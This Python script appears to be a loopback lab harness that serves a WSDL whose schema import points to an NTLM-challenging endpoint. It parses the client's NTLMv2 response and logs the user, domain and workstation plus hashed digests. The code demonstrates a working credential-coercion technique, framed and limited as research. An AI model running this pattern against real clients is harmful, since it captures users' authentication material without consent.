#!/usr/bin/env python3
"""Inert loopback lab: remote WSDL on port A with an external xsd:import pointing
at an NTLM-challenge HTTP endpoint on port B.

All traffic is loopback-only. The NTLMv2 response is parsed for evidence and
only redacted digests/field metadata are printed/stored; raw NTLM tokens are
never written to disk or stdout.
"""
import argparse, base64, hashlib, http.server, json, os, socketserver, struct, sys, threading, time

PORT_A = 18580
PORT_B = 18581
CHALLENGE = os.urandom(8)
CAPTURE_PATH = None
LOCK = threading.Lock()
STATE = {"requests_a": [], "requests_b": [], "type1_len": None, "type2_sent": False, "type3": None}

WSDL = """<?xml version="1.0" encoding="UTF-8"?>
<wsdl:definitions xmlns:wsdl="http://schemas.xmlsoap.org/wsdl/"
                  xmlns:soap="http://schemas.xmlsoap.org/wsdl/soap/"
                  xmlns:xs="http://www.w3.org/2001/XMLSchema"
                  xmlns:ext="urn:h19:ext"
                  xmlns:tns="urn:h19:svc"
                  targetNamespace="urn:h19:svc">
  <wsdl:types>
    <xs:schema targetNamespace="urn:h19:svc" elementFormDefault="qualified">
      <xs:import namespace="urn:h19:ext" schemaLocation="http://127.0.0.1:%d/evil.xsd"/>
      <xs:element name="Run">
        <xs:complexType><xs:sequence><xs:element ref="ext:E" minOccurs="0"/></xs:sequence></xs:complexType>
      </xs:element>
      <xs:element name="RunResponse">
        <xs:complexType><xs:sequence><xs:element name="r" type="xs:string" minOccurs="0"/></xs:sequence></xs:complexType>
      </xs:element>
    </xs:schema>
  </wsdl:types>
  <wsdl:message name="RunIn"><wsdl:part name="p" element="tns:Run"/></wsdl:message>
  <wsdl:message name="RunOut"><wsdl:part name="p" element="tns:RunResponse"/></wsdl:message>
  <wsdl:portType name="IH19Cred">
    <wsdl:operation name="Run"><wsdl:input message="tns:RunIn"/><wsdl:output message="tns:RunOut"/></wsdl:operation>
  </wsdl:portType>
  <wsdl:binding name="B" type="tns:IH19Cred">
    <soap:binding style="document" transport="http://schemas.xmlsoap.org/soap/http"/>
    <wsdl:operation name="Run"><soap:operation soapAction="urn:R"/><wsdl:input><soap:body use="literal"/></wsdl:input><wsdl:output><soap:body use="literal"/></wsdl:output></wsdl:operation>
  </wsdl:binding>
  <wsdl:service name="S"><wsdl:port name="P" binding="tns:B"><soap:address location="http://127.0.0.1:9/S.svc"/></wsdl:port></wsdl:service>
</wsdl:definitions>
"""

XSD = (b'<?xml version="1.0"?><xs:schema xmlns:xs="http://www.w3.org/2001/XMLSchema" '
       b'targetNamespace="urn:h19:ext" elementFormDefault="qualified">'
       b'<xs:element name="E" type="xs:string"/></xs:schema>')

def av_pair(av_id, value):
    return struct.pack("<HH", av_id, len(value)) + value

def build_type2():
    target_name = "RUNNER".encode("utf-16le")
    domain = "WORKGROUP".encode("utf-16le")
    computer = "RUNNER".encode("utf-16le")
    dns_computer = "runner".encode("utf-16le")
    dns_domain = "workgroup".encode("utf-16le")
    filetime = int((time.time() + 11644473600) * 10000000)
    target_info = (av_pair(1, computer) + av_pair(2, domain) + av_pair(3, dns_computer) +
                   av_pair(4, dns_domain) + av_pair(7, struct.pack("<Q", filetime)) + av_pair(0, b""))
    flags = 0xE28A8235  # NTLMv2/MIC-required flags + target name + version + seal
    version = struct.pack("<BBHBBBB", 6, 1, 7600, 0, 0, 0, 15)
    target_name_offset = 56
    target_info_offset = target_name_offset + len(target_name)
    msg = b"NTLMSSP\x00" + struct.pack("<I", 2)
    msg += struct.pack("<HHI", len(target_name), len(target_name), target_name_offset)
    msg += struct.pack("<I", flags)
    msg += CHALLENGE
    msg += b"\x00" * 8
    msg += struct.pack("<HHI", len(target_info), len(target_info), target_info_offset)
    msg += version + target_name + target_info
    return msg

def b64(b):
    return base64.b64encode(b).decode("ascii")

def parse_type3(b64msg):
    data = base64.b64decode(b64msg)
    if data[:8] != b"NTLMSSP\x00" or struct.unpack_from("<I", data, 8)[0] != 3:
        return {"error": "not NTLMSSP type 3", "len": len(data)}
    fields = []
    off = 12
    for _ in range(6):
        l, m, o = struct.unpack_from("<HHI", data, off)
        fields.append((l, m, o))
        off += 8
    flags = struct.unpack_from("<I", data, off)[0]
    lm_f, nt_f, dom_f, user_f, ws_f, key_f = fields
    def get(f):
        l, m, o = f
        return data[o:o + l]
    nt = get(nt_f)
    domain = get(dom_f).decode("utf-16le", "replace")
    user = get(user_f).decode("utf-16le", "replace")
    ws = get(ws_f).decode("utf-16le", "replace")
    ntlmv2 = len(nt) >= 40 and nt[16:24] == b"\x01\x01\x00\x00\x00\x00\x00\x00"
    blob = nt[16:] if len(nt) > 16 else b""
    av_ids = []
    pos = 0
    while len(blob) >= 36 and pos + 4 <= len(blob):
        # NTLMv2 blob: 0..7 resp/hiresp/reserved, 8..15 timestamp, 16..23 client challenge, 24..27 reserved
        # AV pairs start at 28 (after 0..7 resp header? Standard: 8+8+8+4 = 28, then AV pairs)
        if pos == 0:
            pos = 28
            if len(blob) < pos:
                break
            continue
        if pos + 4 > len(blob):
            break
        av_id, av_len = struct.unpack_from("<HH", blob, pos)
        av_ids.append((av_id, av_len))
        pos += 4 + av_len
        if av_id == 0:
            break
    return {
        "user": user, "domain": domain, "workstation": ws,
        "nt_response_len": len(nt),
        "lm_response_len": len(get(lm_f)),
        "flags": "0x%08x" % flags,
        "extended_session_security": bool(flags & 0x00080000),
        "ntlm_flag": bool(flags & 0x00000200),
        "sign_flag": bool(flags & 0x00000010),
        "key_exchange_flag": bool(flags & 0x40000000),
        "ntlmv2_resp_type": ("0x%02x/0x%02x" % (nt[16], nt[17])) if len(nt) >= 18 else None,
        "looks_like_ntlmv2": bool(ntlmv2),
        "av_pairs": av_ids,
        "nt_response_sha256": hashlib.sha256(nt).hexdigest(),
        "type3_sha256": hashlib.sha256(data).hexdigest(),
        "type3_len": len(data),
    }

def flush_capture():
    if CAPTURE_PATH and STATE["type3"]:
        tmp = CAPTURE_PATH + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(STATE, f, indent=2, default=str)
        os.replace(tmp, CAPTURE_PATH)

class AHandler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def log_message(self, fmt, *args):
        pass
    def do_GET(self):
        with LOCK:
            STATE["requests_a"].append({"path": self.path})
        print("A-GET %s" % self.path, flush=True)
        body = WSDL.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/xml")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

class BHandler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def log_message(self, fmt, *args):
        pass
    def _send(self, code, body=b"", extra=None):
        self.send_response(code)
        self.send_header("Content-Type", "application/xml")
        self.send_header("Content-Length", str(len(body)))
        if extra:
            for k, v in extra.items():
                self.send_header(k, v)
        self.end_headers()
        if body:
            self.wfile.write(body)
    def do_GET(self):
        auth = self.headers.get("Authorization", "")
        with LOCK:
            STATE["requests_b"].append({"path": self.path, "auth_present": bool(auth),
                                        "auth_prefix": auth[:24]})
        print("B-GET path=%s auth_present=%s auth_prefix=%s" % (self.path, bool(auth), auth[:24]), flush=True)
        if not auth:
            self._send(401, extra={"WWW-Authenticate": "NTLM"})
            return
        if auth.upper().startswith("NTLM "):
            token = auth.split(" ", 1)[1]
            try:
                raw = base64.b64decode(token)
            except Exception:
                raw = b""
            mtype = struct.unpack_from("<I", raw, 8)[0] if len(raw) >= 12 and raw[:8] == b"NTLMSSP\x00" else -1
            if mtype == 1:
                with LOCK:
                    STATE["type1_len"] = len(raw)
                    STATE["type2_sent"] = True
                self._send(401, extra={"WWW-Authenticate": "NTLM " + b64(build_type2())})
                return
            if mtype == 3:
                with LOCK:
                    STATE["type3"] = parse_type3(token)
                    flush_capture()
                    print("NTLMCAPTURE " + json.dumps(STATE["type3"], sort_keys=True), flush=True)
                self._send(200, XSD)
                return
        self._send(403)

class ThreadingServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True

def main():
    global CAPTURE_PATH
    ap = argparse.ArgumentParser()
    ap.add_argument("--capture", default=None)
    ap.add_argument("--port-a", type=int, default=PORT_A)
    ap.add_argument("--port-b", type=int, default=PORT_B)
    args = ap.parse_args()
    CAPTURE_PATH = args.capture
    global WSDL
    WSDL = WSDL % args.port_b
    sa = ThreadingServer(("127.0.0.1", args.port_a), AHandler)
    sb = ThreadingServer(("127.0.0.1", args.port_b), BHandler)
    threading.Thread(target=sa.serve_forever, daemon=True).start()
    threading.Thread(target=sb.serve_forever, daemon=True).start()
    print("READY A=%d B=%d" % (args.port_a, args.port_b), flush=True)
    try:
        while True:
            time.sleep(3600)
    except KeyboardInterrupt:
        pass

if __name__ == "__main__":
    main()
